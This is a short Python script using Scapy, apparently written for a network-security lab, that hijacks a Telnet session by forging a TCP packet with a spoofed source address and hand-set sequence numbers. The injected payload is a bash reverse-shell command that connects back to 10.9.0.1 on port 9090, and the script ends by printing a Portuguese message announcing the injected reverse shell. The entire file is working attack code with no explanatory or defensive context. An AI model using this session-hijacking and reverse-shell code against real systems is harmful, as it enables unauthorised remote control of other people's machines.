#!/usr/bin/env python3
from scapy.all import *

ip   = IP(src="10.9.0.6", dst="10.9.0.5")
tcp  = TCP(sport=56446, dport=23, flags="PA", seq=4271452360, ack=2222227500)
data = "/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1\n"
pkt  = ip/tcp/data
ls(pkt)
send(pkt, verbose=0)
print("Reverse shell injetado!")
